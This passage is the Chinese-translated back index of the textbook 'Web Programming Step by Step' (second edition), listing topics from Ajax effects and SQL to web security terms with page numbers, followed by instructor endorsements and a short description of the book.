- 常见错误 .............. 396, 398
- 控件 ................... 406
- 拖放 .............. 399
- Draggable .................. 399
- Drappable .................. 400
- 效果事件 .............. 398
- 效果选项 ............. 397
- 原地编辑 ........... 407
- 链接 .................... 393
- 可排序列表 ............. 403
- 声音 ...................... 407
- 视觉效果 ............. 395
- 可搜索的粉丝网站 ........ 363
- 安全 ................... Ajax ...................... 456
- 攻击 .................... 578
- 代码注入 ............. 585
- 跨站请求伪造 . 579, 617
- 跨站脚本 ....... 579, 585
- 数据库权限 ....... 612
- 拒绝服务 .......... 579
- HTTPS ...................... 616
- 思维模式 .................... 583




- 原则....................578
- 正则表达式...........595
- 会话劫持.............579, 615
- 社会工程学............579
- SQL 注入.................579, 605
- 威胁.......................578
- 验证....................590
- 选择器......................51
  - 类...................参见 类选择器
  - 上下文...............参见 上下文选择器
  - ID............................72
  - 多重......................52
- 语义 HTML......参见 HTML，语义
- 衬线体.........................59
- 服务器端脚本.........149
- 会话.......................553
  - 攻击.......................615
  - 优点...................554
  - 劫持.....................579, 615
  - ID............................553, 615
  - 在 PHP 中........................555
  - 生命周期..................553
  - 存储....................559
- 会话劫持.............615
- 会话 ID....................553
- setTimeout 函数...........426
- 短路求值......310
- Shuffler......................350
- Sortable......................403
- 声音.........................407
- span..........................93
- 特异性...................97
- 启动画面.................263
- SQL...........................11, 493
  - 聚合函数.........504
  - 笛卡尔积.............509
  - 子句.......................493
  - 常见错误.................497, 518, 521
  - 数据库权限..........612
  - 数据库/表信息...........495
  - 设计查询.............513
  - 错误检查................522
  - 注入.....................579, 605
  - 注入，防御................607
  - INSERT 语句..............506
  - 连接..........................509
  - 逻辑运算符.............500
  - 修改数据................506
  - 多表查询...........509
  - 运算符优先级...........537
  - 对结果排序..............502
  - 谓词....................499
  - 预处理语句............610
  - 引用表...........510
  - SELECT 语句..............496
  - 语句....................493
  - WHERE 子句..................499
- SQL 注入.................605
  - 防御.......................607
- SSH...........................3
- 静态内容................148
- Stepp, Marty .....38, 47, 92, 136, 180, 216, 245, 284, 287, 364, 446, 458, 482
- 字符串........................161
  - 解释型...................296
  - JavaScript....................155, 158
  - PHP...........................155, 158
- 结构化查询语言...参见 SQL
- 样式.........................53
  - 嵌入式......................53
  - 行内........................53
  - 页面区块.................91
- 超全局...................233
- 同步通信.....442
- 表.........................33
  - col 和 colgroup..............69
  - 用于布局....................35
  - 边框样式...............102
- TCP...........................3, 5
- TCP/IP........................5
- 终端......................9
- this 关键字..................345
  - 在 JavaScript 中.................190
  - 在 PHP 中........................190
- 定时器.........................426
- Tip Calculator................346
- 顶级域..............8
- 跟踪 Cookie...............542
- Traveler Times................19, 80
  - 最终版本..............85
- 真值........................163, 308
- UDP...........................3, 5
- 极限飞盘..............91, 135
  - 最终版本.................142

- Unicode................................................44
- 亚利桑那大学 ........ 参见 Go Wildcats
- 华盛顿大学....................260
- 非侵入式 JavaScript....................339
  - 样式................................................357
- URL....................................................8
  - 绝对.......................................23
  - 编码.....................................228
  - 相对.......................................23
- URL 编码................................228
- 可用性..........................................254
- 用户
  - 盲人..........................................268
  - 聋人...........................................269
  - 面向用户设计............................255
  - 国际用户............................270
- 用户界面原型设计............258
- 用户登录系统..........................560
  - 最终版本............................570
- 用户研究.....................................258
- 验证.....................................590
  - 显式.....................................592
  - 隐式.....................................590
  - 服务器端..............................593
- 验证器 (W3C)
  - CSS..........................................77
  - HTML.........................................44
  - JavaScript................... 参见 JSLint
- var_dump ....................................192
- 变量
  - 全局 ...... 177, 233, 314, 375, 416, 427, 437, 448, 481
  - JavaScript..............................286
  - 局部.......................................314
  - PHP.........................................157
  - 引用...............................158
- vertical-align.............................123
- 视频............................................41
- visibility 属性....................130, 132
- 词汇测验
  - 最终版本..........................248
- 空元素...........................20
- W3C.......................................3, 12, 44
  - CSS 验证器..........................77
  - XHTML 验证器......................44

- W3Schools ...... 88, 145, 203, 252, 378, 488, 575
- 华盛顿州立大学 ......... 260, 参见 urejects.com
- Web 浏览器....................................7
- Web 设计
  - 可访问性............................268
  - 网站图示...................258
  - 表单......................................265
  - 布局.....................................259
  - 链接......................................263
  - 屏幕分辨率....................262
  - UI 原型设计.........................258
  - 用户研究...............................258
- Web 模式..................................263
- Web 服务器.....................................7
- Web 标准..............................44
- WebM...........................................43
- whatsmyip.com..............................4
- 空白..................................259
- 小部件.........................................267
- width 属性.............................121
- Wikipedia .... 12, 48, 88, 364, 440, 488, 537, 575
- window 对象..............................336
  - 事件.....................................341
  - 方法...................................337
- window.onload............................339
- Windows Media............................43
- 每日一词
  - 最终版本..........................199
- 世界数据库.........................527
- 万维网.........................2
- WWW.......................................7
- WYSIWYG..................................44
- XHTML........... 14, 参见 HTML
- xkcd (漫画)...........................610
- XML.......................................11, 458
- 文档对象模型................462
  - 文档结构...................459
  - 文档标签...........................459
  - 处理数据......................460
  - 架构...................................459
- XMLHttpRequest.........................442, 462
  - 获取数据..........................445
  - 属性...............................450
- XSS.................... 参见 跨站脚本
- z-index 属性.........................130
- 邮政编码...................................420, 422

> "Web Programming Step by Step" 汇集了此前无法在单一教材中找到的主题，其写作水平适合来自各个学科（而不仅仅是计算机科学）的学生。
> — 迈克尔·赫内西，俄勒冈大学

> 这本书是我用过的用于 Web 编程入门课程的最全面的教材。书中充满了具体示例，条理清晰、逻辑严谨，并包含初学者构建精彩网站所需的全面技术集合。
> — 布赖恩·摩根，马歇尔大学

> 这本书写作精良，示例引人入胜。它是客户端-服务器编程材料的独特组合。要在一本不啰嗦、注重示例的单一教材中找到所有这些材料并不容易。每章末尾的网站参考是极好的补充。额外材料是主动学习的瑰宝，包含有趣的实验作业和家庭作业，类似于现实世界的项目。
> — 塞尼娅·蒙特鲁伊多，杰克逊维尔大学

《Web Programming Step by Step》（第二版）是使用现代编程语言和工具编写交互式网站和应用程序的入门教材。本教材专为修读 Web 编程入门课程的学生设计，这些学生之前已有一定的编程基础（相当于 CS1 课程）或更多。本书面向广泛读者编写，其中的材料已在华盛顿大学及其他院校的课堂上被成千上万的本科生使用。

第二版扩展了之前的覆盖范围，增加了 HTML5、CSS3、Web 安全性、Cookie、会话、JSON、多媒体、Web 设计、面向对象编程等内容。

